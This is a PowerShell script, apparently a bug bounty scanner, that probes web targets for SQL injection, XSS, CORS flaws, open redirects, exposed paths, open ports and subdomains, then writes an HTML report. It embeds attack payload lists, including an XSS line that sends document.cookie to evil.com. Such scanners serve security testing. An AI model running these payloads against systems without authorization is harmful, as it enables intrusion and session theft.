#requires -Version 5.1

<#
.SYNOPSIS
    Bug Bounty Vulnerability Scanner - Scans domains for common web vulnerabilities
.DESCRIPTION
    A multi-threaded web vulnerability scanner that checks for:
    - Missing security headers
    - SSL/TLS misconfigurations
    - Open ports
    - SQL Injection vulnerabilities
    - Cross-Site Scripting (XSS)
    - Directory traversal
    - CORS misconfigurations
    - Information disclosure
    - Open redirects
    - Subdomain enumeration
    Generates detailed HTML reports.
.EXAMPLE
    .\BugBountyScanner.ps1 -Target "example.com" -Output "C:\reports"
    .\BugBountyScanner.ps1 -TargetList "C:\domains.txt" -Threads 10
#>

param(
    [Parameter(ParameterSetName = "Single")]
    [string]$Target,

    [Parameter(ParameterSetName = "Multi")]
    [string]$TargetList,

    [int]$Threads = 5,
    [string]$Output = "$PSScriptRoot\bugbounty_reports",
    [switch]$NoPortScan,
    [switch]$NoBruteForce,
    [int]$TimeoutSeconds = 15,
    [string]$UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) BugBountyScanner/1.0"
)

# ---------- Global Config ----------
$Script:VERSION = "2.0.0"
$Script:START_TIME = Get-Date
$Script:ScanResults = @()
$Script:Vulnerabilities = @()
$Script:TotalRequests = 0
$Script:ScriptScope = [System.Threading.Thread]::CurrentThread.CurrentCulture
Add-Type -AssemblyName System.Web -ErrorAction SilentlyContinue

# Common ports for web services
$Script:COMMON_PORTS = @(80, 443, 8080, 8443, 3000, 8000, 8888, 9090, 9443, 7443, 5000, 9000)

# Common admin/sensitive paths for directory brute-force
$Script:COMMON_PATHS = @(
    "/admin", "/login", "/wp-admin", "/administrator", "/backup",
    "/.env", "/.git/config", "/config", "/db", "/phpinfo.php",
    "/robots.txt", "/sitemap.xml", "/crossdomain.xml", "/.htaccess",
    "/server-status", "/api", "/swagger", "/graphql", "/.well-known/",
    "/wp-json", "/vendor", "/.DS_Store", "/info.php", "/test.php",
    "/debug", "/console", "/actuator", "/health", "/api/v1",
    "/api/v2", "/api/swagger", "/api/docs", "/api/health",
    "/assets/", "/backup.zip", "/dump.sql", "/database.sql"
)

# SQL Injection test payloads
$Script:SQLI_PAYLOADS = @(
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' UNION SELECT 1,2,3 --",
    "' OR 1=1--",
    "1' AND 1=1--",
    "1' AND 1=2--",
    "' WAITFOR DELAY '0:0:5'--",
    "' OR SLEEP(5)--",
    "' UNION ALL SELECT NULL,NULL,NULL--",
    "admin'--",
    "' OR 'x'='x"
)

# XSS test payloads
$Script:XSS_PAYLOADS = @(
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<svg onload=alert(1)>',
    '<body onload=alert(1)>',
    'javascript:alert(1)',
    '"><img src=x onerror=alert(1)>',
    '<script>fetch("https://evil.com/"+document.cookie)</script>',
    "'';!--`"<XSS>=&{()}"
)

# Open redirect test payloads
$Script:REDIRECT_PAYLOADS = @(
    "//evil.com",
    "https://evil.com",
    "//evil.com/",
    "/\\evil.com",
    "https:/\\evil.com"
)

# Security headers that should be present
$Script:SECURITY_HEADERS = @{
    "Strict-Transport-Security" = "Missing HSTS header - risk of SSL stripping attacks"
    "X-Content-Type-Options" = "Missing X-Content-Type-Options header - risk of MIME sniffing"
    "X-Frame-Options" = "Missing X-Frame-Options header - risk of clickjacking"
    "X-XSS-Protection" = "Missing X-XSS-Protection header"
    "Content-Security-Policy" = "Missing CSP header - risk of XSS attacks"
    "Referrer-Policy" = "Missing Referrer-Policy header"
    "Permissions-Policy" = "Missing Permissions-Policy header"
    "Cache-Control" = "Missing Cache-Control header for sensitive data"
}

# ---------- Helper Functions ----------
function Write-Banner {
    $banner = @"
  ____        _     ____               _              ____                      _       _
 | __ )  ___ | |_  | __ )  ___  _   _ | |_  ___  _ _ / ___|  ___  __ _ _ __ ___| |_ ___| |
 |  _ \ / _ \| __| |  _ \ / _ \| | | || __|/ _ \| '_|\___ \ / _ \/ _` | '__/ __| __/ __| |
 | |_) | (_) | |_  | |_) | (_) | |_| || |_| (_) | | |  ___) |  __/ (_| | |  \__ \ |_\__ \_|
 |____/ \___/ \__| |____/ \___/ \__,_| \__|\___/|_| |_|____/ \___|\__,_|_|  |___/\__|___(_)
    v$($Script:VERSION) - Bug Bounty Vulnerability Scanner
"@
    Write-Host $banner -ForegroundColor Cyan
}

function Write-Log {
    param(
        [string]$Message,
        [ConsoleColor]$Color = "White"
    )
    $timestamp = Get-Date -Format "HH:mm:ss"
    Write-Host "[$timestamp] $Message" -ForegroundColor $Color
}

function Invoke-WebRequestSafe {
    param(
        [string]$Uri,
        [string]$Method = "GET",
        [hashtable]$Headers = @{},
        [string]$Body = $null,
        [int]$Timeout = $Script:TimeoutSeconds,
        [string]$ContentType = $null
    )

    $Script:TotalRequests++
    $params = @{
        Uri = $Uri
        Method = $Method
        UseBasicParsing = $true
        Headers = @{ "User-Agent" = $Script:UserAgent }
        TimeoutSec = $Timeout
        ErrorAction = "SilentlyContinue"
        MaximumRedirection = 5
    }

    if ($Headers.Count -gt 0) {
        foreach ($h in $Headers.Keys) { $params.Headers[$h] = $Headers[$h] }
    }

    if ($Body) { $params.Body = $Body }
    if ($ContentType) { $params.ContentType = $ContentType }

    try {
        $response = Invoke-WebRequest @params
        return $response
    }
    catch {
        if ($_.Exception.Response) {
            return $_.Exception.Response
        }
        return $null
    }
}

function Test-TCPConnection {
    param([string]$Hostname, [int]$Port, [int]$TimeoutMs = 3000)
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $asyncResult = $client.BeginConnect($Hostname, $Port, $null, $null)
        $waithandle = $asyncResult.AsyncWaitHandle
        if ($waithandle.WaitOne($TimeoutMs, $false)) {
            if ($client.Connected) {
                $client.EndConnect($asyncResult) | Out-Null
                $client.Close()
                return $true
            }
        }
        $client.Close()
        return $false
    }
    catch { return $false }
}

# ---------- Scan Modules ----------

function Invoke-HeaderScan {
    param([string]$Url, [string]$Domain)
    Write-Log "Checking security headers for $Url" -Color "Yellow"

    $response = Invoke-WebRequestSafe -Uri $Url -Timeout 10
    if (-not $response -or -not $response.Headers) {
        Write-Log "  [WARN] No response from $Url" -Color "Red"
        return
    }

    $results = @()
    foreach ($header in $Script:SECURITY_HEADERS.Keys) {
        $present = $false
        foreach ($respHeader in $response.Headers.Keys) {
            if ($respHeader -like "*$header*") {
                $present = $true
                break
            }
        }
        if (-not $present) {
            $sev = if (@("Strict-Transport-Security","X-Content-Type-Options","X-Frame-Options") -contains $header) { "High" } else { "Medium" }
            $results += [PSCustomObject]@{
                Type = "Security Header"
                Severity = $sev
                Domain = $Domain
                Url = $Url
                Finding = "Missing $header"
                Detail = $Script:SECURITY_HEADERS[$header]
                Recommendation = "Set the $header header in your server configuration"
            }
        }
    }

    # Check for server info disclosure
    if ($response.Headers["Server"]) {
        $server = $response.Headers["Server"]
        $results += [PSCustomObject]@{
            Type = "Information Disclosure"
            Severity = "Low"
            Domain = $Domain
            Url = $Url
            Finding = "Server header exposes: $server"
            Detail = "Server version information can help attackers target specific vulnerabilities"
            Recommendation = "Obfuscate or remove the Server header"
        }
    }

    if ($response.Headers["X-Powered-By"]) {
        $powered = $response.Headers["X-Powered-By"]
        $results += [PSCustomObject]@{
            Type = "Information Disclosure"
            Severity = "Low"
            Domain = $Domain
            Url = $Url
            Finding = "X-Powered-By header exposes: $powered"
            Detail = "Technology stack info aids attackers in targeting known vulnerabilities"
            Recommendation = "Remove or obfuscate the X-Powered-By header"
        }
    }

    return $results
}

function Invoke-SSLScan {
    param([string]$Domain)
    Write-Log "Checking SSL/TLS for $Domain`:443" -Color "Yellow"

    $results = @()
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $async = $tcp.BeginConnect($Domain, 443, $null, $null)
        if (-not $async.AsyncWaitHandle.WaitOne(5000, $false)) {
            $tcp.Close()
            Write-Log "  [INFO] SSL port not open on $Domain" -Color "DarkYellow"
            return $results
        }
        $tcp.EndConnect($async) | Out-Null

        $sslStream = New-Object System.Net.Security.SslStream($tcp.GetStream(), $false, {
            param($sender, $cert, $chain, $errors) return $true
        })
        $sslStream.AuthenticateAsClient($Domain, $null, "Tls12", $false)
        $cert = $sslStream.RemoteCertificate

        if ($cert) {
            $cert2 = [System.Security.Cryptography.X509Certificates.X509Certificate2]$cert
            $expiry = $cert2.NotAfter
            $issuer = $cert2.Issuer
            $subject = $cert2.Subject

            Write-Log "  Cert issuer: $issuer, expires: $expiry" -Color "Gray"

            if ($expiry -lt (Get-Date).AddDays(30)) {
                $results += [PSCustomObject]@{
                    Type = "SSL/TLS"
                    Severity = "High"
                    Domain = $Domain
                    Url = "https://$Domain"
                    Finding = "SSL certificate expires within 30 days"
                    Detail = "Certificate expires on $expiry. Issuer: $issuer"
                    Recommendation = "Renew the SSL certificate before expiry"
                }
            }
            if ($subject -notlike "*$Domain*") {
                $results += [PSCustomObject]@{
                    Type = "SSL/TLS"
                    Severity = "Medium"
                    Domain = $Domain
                    Url = "https://$Domain"
                    Finding = "SSL certificate CN does not match domain"
                    Detail = "Certificate subject: $subject"
                    Recommendation = "Ensure the certificate CN matches the domain name"
                }
            }
        }
        $sslStream.Close()
        $tcp.Close()
    }
    catch {
        Write-Log "  [WARN] SSL check failed: $_" -Color "Red"
    }

    return $results
}

function Invoke-PortScan {
    param([string]$Domain)
    Write-Log "Scanning open ports on $Domain" -Color "Yellow"

    $openPorts = @()
    $totalPorts = $Script:COMMON_PORTS.Count

    for ($i = 0; $i -lt $totalPorts; $i++) {
        $port = $Script:COMMON_PORTS[$i]
        $pct = [math]::Round(($i + 1) / $totalPorts * 100)
        Write-Progress -Activity "Port Scanning $Domain" -Status "$pct% - Port $port" -PercentComplete $pct

        $open = Test-TCPConnection -Hostname $Domain -Port $port -TimeoutMs 3000
        if ($open) {
            Write-Log "  [OPEN] Port $port" -Color "Green"
            $openPorts += $port

            # Try HTTP to detect service
            $proto = if ($port -eq 443 -or $port -eq 8443 -or $port -eq 9443) { "https" } else { "http" }
            $url = "$proto`://$Domain`:$port"
            $resp = Invoke-WebRequestSafe -Uri $url -Timeout 5
            $banner = if ($resp -and $resp.Headers["Server"]) { $resp.Headers["Server"] } else { "Unknown" }
            $statusCode = if ($resp) { $resp.StatusCode } else { "No HTTP response" }

            $Script:Vulnerabilities += [PSCustomObject]@{
                Type = "Open Port"
                Severity = "Info"
                Domain = $Domain
                Url = $url
                Finding = "Open port $port ($banner - HTTP $statusCode)"
                Detail = "Service on port $port may expose additional attack surface"
                Recommendation = "Close unused ports; restrict access to necessary services"
            }
        }
        else {
            Write-Log "  [CLOSED] Port $port" -Color "DarkGray"
        }
    }

    Write-Progress -Activity "Port Scanning $Domain" -Completed

    return $openPorts
}

function Invoke-DirectoryBruteForce {
    param([string]$Url, [string]$Domain)
    Write-Log "Brute-forcing common paths on $Url" -Color "Yellow"

    $results = @()
    $totalPaths = $Script:COMMON_PATHS.Count

    for ($i = 0; $i -lt $totalPaths; $i++) {
        $path = $Script:COMMON_PATHS[$i]
        $pct = [math]::Round(($i + 1) / $totalPaths * 100)
        Write-Progress -Activity "Directory Brute Force $Url" -Status "$pct% - $path" -PercentComplete $pct

        $fullUrl = $Url.TrimEnd('/') + $path
        $response = Invoke-WebRequestSafe -Uri $fullUrl -Timeout 5

        if ($response -and $response.StatusCode -eq 200) {
            $contentLen = if ($response.RawContentLength) { "$($response.RawContentLength) bytes" } else { "unknown size" }
            Write-Log "  [FOUND] $fullUrl (Status: 200, $contentLen)" -Color "Green"

            $sev = if ($path -match '\.(env|git|sql|zip|bak|conf)$') { "High" } else { "Medium" }
            $results += [PSCustomObject]@{
                Type = "Exposed Path"
                Severity = $sev
                Domain = $Domain
                Url = $fullUrl
                Finding = "Exposed path: $path"
                Detail = "HTTP 200 - $contentLen"
                Recommendation = "Remove or restrict access to this path"
            }
        }
        elseif ($response -and $response.StatusCode -ne 404 -and $response.StatusCode -ne 301 -and $response.StatusCode -ne 302) {
            Write-Log "  [INTERESTING] $fullUrl (Status: $($response.StatusCode))" -Color "Yellow"
            $results += [PSCustomObject]@{
                Type = "Exposed Path"
                Severity = "Low"
                Domain = $Domain
                Url = $fullUrl
                Finding = "Path returns non-404: $path (HTTP $($response.StatusCode))"
                Detail = "This path returned a non-404 status and may warrant further investigation"
                Recommendation = "Verify if this path should be publicly accessible"
            }
        }
    }

    Write-Progress -Activity "Directory Brute Force $Url" -Completed
    return $results
}

function Invoke-SQLInjectionScan {
    param([string]$Url, [string]$Domain)
    Write-Log "Testing SQL Injection on $Url" -Color "Yellow"

    $results = @()
    $parsed = [System.Uri]$Url
    $queryParams = @()

    # Parse query parameters
    if ($parsed.Query) {
        $query = $parsed.Query.TrimStart('?')
        $pairs = $query -split '&'
        foreach ($pair in $pairs) {
            $kv = $pair -split '=', 2
            if ($kv.Count -eq 2) {
                $queryParams += @{ Key = $kv[0]; Value = [System.Net.WebUtility]::UrlDecode($kv[1]) }
            }
        }
    }

    # If no query params, try form submission on the page
    if ($queryParams.Count -eq 0) {
        $response = Invoke-WebRequestSafe -Uri $Url -Timeout 10
        if ($response -and $response.Content -match '<form') {
            Write-Log "  [INFO] No URL params found; form-based SQLi detection limited" -Color "Yellow"
            # Check for error-based detection on base page
            foreach ($payload in $Script:SQLI_PAYLOADS) {
                $testUrl = $Url.TrimEnd('/') + "?id=" + [System.Net.WebUtility]::UrlEncode($payload)
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
                if ($resp) {
                    $body = $resp.Content
                    if ($body -match "(SQL syntax|MySQL|ORA-|SQLITE|syntax error|unclosed quotation|Warning: mysql|Microsoft OLE DB)") {
                        $results += [PSCustomObject]@{
                            Type = "SQL Injection"
                            Severity = "Critical"
                            Domain = $Domain
                            Url = $testUrl
                            Finding = "Potential SQL Injection via 'id' parameter"
                            Detail = "Database error message detected with payload: $payload"
                            Recommendation = "Use parameterized queries and input validation"
                        }
                        break
                    }
                }
            }
            return $results
        }
    }

    # Test each parameter with SQLi payloads
    foreach ($param in $queryParams) {
        foreach ($payload in $Script:SQLI_PAYLOADS) {
            $testUrl = $Url
            $encodedPayload = [System.Net.WebUtility]::UrlEncode($payload)
            $testUrl = $testUrl -replace [regex]::Escape($param.Value), $encodedPayload

            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
            if ($resp) {
                $body = $resp.Content
                if ($body -match "(SQL syntax|MySQL|ORA-|SQLITE|syntax error|unclosed quotation|Warning: mysql|Microsoft OLE DB|PDOException|psql)") {
                    Write-Log "  [!] SQL Injection detected on param '$($param.Key)' with payload '$payload'" -Color "Red"
                    $results += [PSCustomObject]@{
                        Type = "SQL Injection"
                        Severity = "Critical"
                        Domain = $Domain
                        Url = $testUrl
                        Finding = "SQL Injection in parameter '$($param.Key)'"
                        Detail = "Database error triggered with payload: $payload"
                        Recommendation = "Use parameterized queries and input validation"
                    }
                    break
                }

                # Timing-based detection for SLEEP/WAITFOR
                if ($payload -match "(SLEEP|WAITFOR)") {
                    $sw = [System.Diagnostics.Stopwatch]::StartNew()
                    $timeResp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 10
                    $sw.Stop()
                    if ($sw.Elapsed.TotalSeconds -ge 4) {
                        Write-Log "  [!] Time-based SQL Injection detected on param '$($param.Key)'" -Color "Red"
                        $results += [PSCustomObject]@{
                            Type = "SQL Injection"
                            Severity = "Critical"
                            Domain = $Domain
                            Url = $testUrl
                            Finding = "Time-based SQL Injection in parameter '$($param.Key)'"
                            Detail = "Response took $([math]::Round($sw.Elapsed.TotalSeconds, 2))s with payload: $payload"
                            Recommendation = "Use parameterized queries and input validation"
                        }
                        break
                    }
                }
            }
        }
    }

    return $results
}

function Invoke-XSSScan {
    param([string]$Url, [string]$Domain)
    Write-Log "Testing XSS on $Url" -Color "Yellow"

    $results = @()
    $parsed = [System.Uri]$Url
    $queryParams = @()

    if ($parsed.Query) {
        $query = $parsed.Query.TrimStart('?')
        $pairs = $query -split '&'
        foreach ($pair in $pairs) {
            $kv = $pair -split '=', 2
            if ($kv.Count -eq 2) {
                $queryParams += @{ Key = $kv[0]; Value = [System.Net.WebUtility]::UrlDecode($kv[1]) }
            }
        }
    }

    # If no params, inject a test parameter
    if ($queryParams.Count -eq 0) {
        $testPayload = [System.Net.WebUtility]::UrlEncode("<script>alert(1)</script>")
        $testUrl = $Url.TrimEnd('/') + "?q=$testPayload"
        $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
        if ($resp -and $resp.Content -match "<script>alert\(1\)</script>") {
            $results += [PSCustomObject]@{
                Type = "Cross-Site Scripting (XSS)"
                Severity = "High"
                Domain = $Domain
                Url = $testUrl
                Finding = "Reflected XSS via 'q' parameter"
                Detail = "Script payload reflected in response without sanitization"
                Recommendation = "Sanitize all user input; implement CSP header"
            }
        }
        return $results
    }

    foreach ($param in $queryParams) {
        foreach ($payload in $Script:XSS_PAYLOADS) {
            $encodedPayload = [System.Net.WebUtility]::UrlEncode($payload)
            $testUrl = $Url -replace [regex]::Escape($param.Value), $encodedPayload

            $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
            if ($resp -and $resp.Content -match [regex]::Escape($payload)) {
                Write-Log "  [!] Reflected XSS detected on param '$($param.Key)'" -Color "Red"
                $results += [PSCustomObject]@{
                    Type = "Cross-Site Scripting (XSS)"
                    Severity = "High"
                    Domain = $Domain
                    Url = $testUrl
                    Finding = "Reflected XSS in parameter '$($param.Key)'"
                    Detail = "Payload '$payload' reflected unencoded in response"
                    Recommendation = "Sanitize and encode all user input; implement CSP"
                }
                break
            }
        }
    }

    return $results
}

function Invoke-CORSCheck {
    param([string]$Url, [string]$Domain)

    # Use a safe origin to test
    $testOrigin = "https://evil-attacker.com"
    $headers = @{ "Origin" = $testOrigin }

    $response = Invoke-WebRequestSafe -Uri $Url -Headers $headers -Timeout 10
    if (-not $response) { return @() }

    $results = @()
    $allowOrigin = $null
    if ($response.Headers["Access-Control-Allow-Origin"]) {
        $allowOrigin = $response.Headers["Access-Control-Allow-Origin"] -join ", "
    }

    if ($allowOrigin -eq "*") {
        Write-Log "  [!] CORS misconfiguration: Wildcard origin" -Color "Red"
        $results += [PSCustomObject]@{
            Type = "CORS Misconfiguration"
            Severity = "High"
            Domain = $Domain
            Url = $Url
            Finding = "Access-Control-Allow-Origin: * (wildcard)"
            Detail = "Any origin can read responses from this endpoint"
            Recommendation = "Restrict CORS to specific trusted origins"
        }
    }
    elseif ($allowOrigin -match [regex]::Escape($testOrigin)) {
        Write-Log "  [!] CORS misconfiguration: Origin reflection" -Color "Red"
        $results += [PSCustomObject]@{
            Type = "CORS Misconfiguration"
            Severity = "High"
            Domain = $Domain
            Url = $Url
            Finding = "Access-Control-Allow-Origin reflects arbitrary origins"
            Detail = "The origin header value is reflected in ACAO header"
            Recommendation = "Whitelist specific trusted origins instead of reflecting"
        }
    }

    if ($response.Headers["Access-Control-Allow-Credentials"] -eq "true" -and $allowOrigin -ne $null -and $allowOrigin -ne $Domain) {
        $results += [PSCustomObject]@{
            Type = "CORS Misconfiguration"
            Severity = "High"
            Domain = $Domain
            Url = $Url
            Finding = "Access-Control-Allow-Credentials: true with non-restrictive origin"
            Detail = "Credentials allowed cross-origin, enabling potential data theft"
            Recommendation = "Disable credentials for cross-origin requests or restrict origin"
        }
    }

    return $results
}

function Invoke-OpenRedirectScan {
    param([string]$Url, [string]$Domain)
    Write-Log "Testing Open Redirect on $Url" -Color "Yellow"

    $results = @()
    $redirectParams = @("url", "redirect", "return", "next", "target", "dest", "destination", "redirect_uri", "redirect_url", "continue", "to", "out", "view", "dir", "location", "path", "page", "link")

    $parsed = [System.Uri]$Url
    $queryParams = @()

    if ($parsed.Query) {
        $query = $parsed.Query.TrimStart('?')
        $pairs = $query -split '&'
        foreach ($pair in $pairs) {
            $kv = $pair -split '=', 2
            if ($kv.Count -eq 2) {
                $queryParams += @{ Key = $kv[0]; Value = $kv[1] }
            }
        }
    }

    foreach ($param in $queryParams) {
        if ($param.Key.ToLower() -in $redirectParams) {
            foreach ($payload in $Script:REDIRECT_PAYLOADS) {
                $encodedPayload = [System.Net.WebUtility]::UrlEncode($payload)
                $testUrl = $Url -replace [regex]::Escape($param.Value), $encodedPayload

                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 10 -Headers @{ "User-Agent" = $Script:UserAgent }
                if ($resp) {
                    # Check if redirected to external domain
                    if ($resp.StatusCode -in @(301, 302, 303, 307, 308)) {
                        $location = if ($resp.Headers["Location"]) { $resp.Headers["Location"] } else { "" }
                        if ($location -match "^(//|https?://)" -and $location -notmatch [regex]::Escape($Domain)) {
                            Write-Log "  [!] Open redirect on param '$($param.Key)' -> $location" -Color "Red"
                            $results += [PSCustomObject]@{
                                Type = "Open Redirect"
                                Severity = "Medium"
                                Domain = $Domain
                                Url = $testUrl
                                Finding = "Open redirect via parameter '$($param.Key)'"
                                Detail = "Redirects to external URL: $location"
                                Recommendation = "Validate redirect URLs against a whitelist"
                            }
                            break
                        }
                    }
                }
            }
        }
    }

    return $results
}

function Invoke-SubdomainEnumeration {
    param([string]$Domain)
    Write-Log "Enumerating subdomains for $Domain" -Color "Yellow"

    $results = @()
    $subdomains = @("www", "mail", "admin", "api", "dev", "test", "staging", "blog", "shop", "app",
                     "m", "mobile", "cdn", "static", "media", "img", "assets", "docs", "help",
                     "support", "forum", "community", "status", "portal", "secure", "login",
                     "dashboard", "monitor", "grafana", "jenkins", "wiki", "gitlab", "jira",
                     "confluence", "vpn", "remote", "webmail", "owa", "autodiscover")

    $foundSubs = @()
    foreach ($sub in $subdomains) {
        $fullDomain = "$sub.$Domain"
        try {
            $hostEntry = [System.Net.Dns]::GetHostEntry($fullDomain)
            if ($hostEntry) {
                $ips = ($hostEntry.AddressList | ForEach-Object { $_.IPAddressToString }) -join ", "
                Write-Log "  [FOUND] $fullDomain -> $ips" -Color "Green"
                $foundSubs += [PSCustomObject]@{ Subdomain = $fullDomain; IPs = $ips }

                $Script:Vulnerabilities += [PSCustomObject]@{
                    Type = "Subdomain Discovery"
                    Severity = "Info"
                    Domain = $Domain
                    Url = "https://$fullDomain"
                    Finding = "Discovered subdomain: $fullDomain ($ips)"
                    Detail = "Subdomains expand the attack surface"
                    Recommendation = "Review subdomains for outdated or unmaintained services"
                }
            }
        }
        catch { }
    }

    return $foundSubs
}

# ---------- Report Generation ----------

function New-HTMLReport {
    param(
        [string]$Domain,
        [array]$Vulns,
        [string]$OutputPath,
        [int]$OpenPortsCount,
        [int]$SubdomainsFound
    )

    $timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    $duration = (Get-Date) - $Script:START_TIME
    $durationStr = "{0:hh}:{0:mm}:{0:ss}" -f $duration
    $totalVulns = $Vulns.Count

    $criticalCount = ($Vulns | Where-Object { "$($_.Severity)" -eq "Critical" }).Count
    $highCount = ($Vulns | Where-Object { "$($_.Severity)" -eq "High" }).Count
    $mediumCount = ($Vulns | Where-Object { "$($_.Severity)" -eq "Medium" }).Count
    $lowCount = ($Vulns | Where-Object { "$($_.Severity)" -eq "Low" }).Count
    $infoCount = ($Vulns | Where-Object { "$($_.Severity)" -eq "Info" }).Count

    # Build vuln rows
    $sb = New-Object System.Text.StringBuilder
    foreach ($vuln in $Vulns) {
        $badgeClass = switch ($vuln.Severity) {
            "Critical" { "danger" }
            "High"     { "warning" }
            "Medium"   { "info" }
            default    { "secondary" }
        }
        [void]$sb.Append(@"
<tr>
    <td><span class="badge badge-$badgeClass">$($vuln.Severity)</span></td>
    <td>$($vuln.Type)</td>
    <td>$($vuln.Url)</td>
    <td>$($vuln.Finding)</td>
    <td>$($vuln.Detail)</td>
    <td>$($vuln.Recommendation)</td>
</tr>
"@)
    }
    $vulnRows = $sb.ToString()

    # Build severity bar section
    $severityBarHtml = ""
    if ($totalVulns -gt 0) {
        $c = [math]::Round(($criticalCount + 0) / ($totalVulns + 0.001) * 100, 1)
        $h = [math]::Round(($highCount + 0) / ($totalVulns + 0.001) * 100, 1)
        $m = [math]::Round(($mediumCount + 0) / ($totalVulns + 0.001) * 100, 1)
        $l = [math]::Round(($lowCount + 0) / ($totalVulns + 0.001) * 100, 1)
        $i = [math]::Round(($infoCount + 0) / ($totalVulns + 0.001) * 100, 1)
        $severityBarHtml = @"
        <div class="progress-container">
            <div class="progress-label">
                <span>Severity Distribution</span>
                <span>C:$($criticalCount + 0) H:$($highCount + 0) M:$($mediumCount + 0) L:$($lowCount + 0) I:$($infoCount + 0)</span>
            </div>
            <div class="severity-bar">
                <div class="seg" style="width: $c%; background: #dc3545;" title="Critical $c%"></div>
                <div class="seg" style="width: $h%; background: #fd7e14;" title="High $h%"></div>
                <div class="seg" style="width: $m%; background: #ffc107;" title="Medium $m%"></div>
                <div class="seg" style="width: $l%; background: #17a2b8;" title="Low $l%"></div>
                <div class="seg" style="width: $i%; background: #6c757d;" title="Info $i%"></div>
                <div class="seg" style="width: 0%; background: transparent;" title=""></div>
            </div>
        </div>
"@
    }

    # Build findings section
    $findingsHtml = ""
    if ($totalVulns -eq 0) {
        $findingsHtml = "<div style='text-align:center;padding:50px;color:#667788;'><div style='font-size:3em;margin-bottom:15px;'>" + [char]0x2705 + "</div><h3>No vulnerabilities detected</h3><p>The scan completed without finding any security issues.</p></div>"
    } else {
        $findingsHtml = @"
        <div style='overflow-x:auto;'>
        <table class='findings-table'>
            <thead>
                <tr>
                    <th>Severity</th>
                    <th>Type</th>
                    <th>URL</th>
                    <th>Finding</th>
                    <th>Detail</th>
                    <th>Recommendation</th>
                </tr>
            </thead>
            <tbody>
                $vulnRows
            </tbody>
        </table>
        </div>
"@
    }

    $html = @"
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Bug Bounty Scan Report - $Domain</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, sans-serif; background: #0a0a0f; color: #e0e0e0; padding: 0; margin: 0; }
        .container { max-width: 1400px; margin: 0 auto; padding: 20px; }
        .header { background: linear-gradient(135deg, #1a1a2e 0%, #16213e 50%, #0f3460 100%); padding: 40px; border-radius: 12px; margin-bottom: 30px; border: 1px solid #2a2a4a; text-align: center; }
        .header h1 { font-size: 2.2em; color: #e94560; margin-bottom: 10px; letter-spacing: 2px; }
        .header .subtitle { color: #8899aa; font-size: 1.1em; }
        .header .meta { margin-top: 15px; color: #667788; font-size: 0.9em; }
        .header .meta span { margin: 0 15px; }
        .stats-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 15px; margin-bottom: 30px; }
        .stat-card { background: #12121c; border: 1px solid #2a2a4a; border-radius: 10px; padding: 25px; text-align: center; }
        .stat-card .number { font-size: 2.5em; font-weight: bold; color: #e94560; }
        .stat-card .label { color: #8899aa; margin-top: 5px; font-size: 0.9em; }
        .stat-card.critical .number { color: #dc3545; }
        .stat-card.high .number { color: #fd7e14; }
        .stat-card.medium .number { color: #ffc107; }
        .stat-card.low .number { color: #17a2b8; }
        .stat-card.info .number { color: #6c757d; }
        .severity-bar { display: flex; height: 8px; border-radius: 4px; overflow: hidden; margin-bottom: 30px; }
        .severity-bar .seg { transition: width 0.3s; }
        .findings-table { width: 100%; border-collapse: collapse; background: #12121c; border-radius: 10px; overflow: hidden; border: 1px solid #2a2a4a; }
        .findings-table th { background: #1a1a2e; padding: 12px 15px; text-align: left; font-weight: 600; color: #8899aa; font-size: 0.85em; text-transform: uppercase; letter-spacing: 1px; border-bottom: 2px solid #2a2a4a; }
        .findings-table td { padding: 12px 15px; border-bottom: 1px solid #1a1a2e; font-size: 0.9em; color: #c0c0c0; word-break: break-all; }
        .findings-table tr:hover td { background: #1a1a2e; }
        .badge { display: inline-block; padding: 3px 10px; border-radius: 12px; font-size: 0.75em; font-weight: 600; text-transform: uppercase; letter-spacing: 0.5px; }
        .badge-danger { background: #dc3545; color: #fff; }
        .badge-warning { background: #fd7e14; color: #fff; }
        .badge-info { background: #ffc107; color: #000; }
        .badge-secondary { background: #6c757d; color: #fff; }
        .footer { text-align: center; padding: 30px; color: #667788; font-size: 0.85em; }
        .progress-container { margin-bottom: 20px; }
        .progress-label { display: flex; justify-content: space-between; color: #8899aa; margin-bottom: 5px; font-size: 0.85em; }
        h2 { color: #e0e0e0; margin: 30px 0 15px 0; font-weight: 500; }
        .media-query { display: none; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>[BUG BOUNTY SCAN REPORT]</h1>
            <div class="subtitle">Vulnerability Assessment for $Domain</div>
            <div class="meta">
                <span>[$timestamp]</span>
                <span>[$durationStr]</span>
                <span>[$($Script:TotalRequests) Requests]</span>
            </div>
        </div>

        <div class="stats-grid">
            <div class="stat-card critical">
                <div class="number">$($criticalCount + 0)</div>
                <div class="label">Critical</div>
            </div>
            <div class="stat-card high">
                <div class="number">$($highCount + 0)</div>
                <div class="label">High</div>
            </div>
            <div class="stat-card medium">
                <div class="number">$($mediumCount + 0)</div>
                <div class="label">Medium</div>
            </div>
            <div class="stat-card low">
                <div class="number">$($lowCount + 0)</div>
                <div class="label">Low</div>
            </div>
            <div class="stat-card info">
                <div class="number">$($infoCount + 0)</div>
                <div class="label">Info</div>
            </div>
        </div>

        $severityBarHtml

        <h2>Scan Summary</h2>
        <div class="stats-grid">
            <div class="stat-card"><div class="number">$($totalVulns + 0)</div><div class="label">Total Findings</div></div>
            <div class="stat-card"><div class="number">$($OpenPortsCount + 0)</div><div class="label">Open Ports</div></div>
            <div class="stat-card"><div class="number">$($SubdomainsFound + 0)</div><div class="label">Subdomains</div></div>
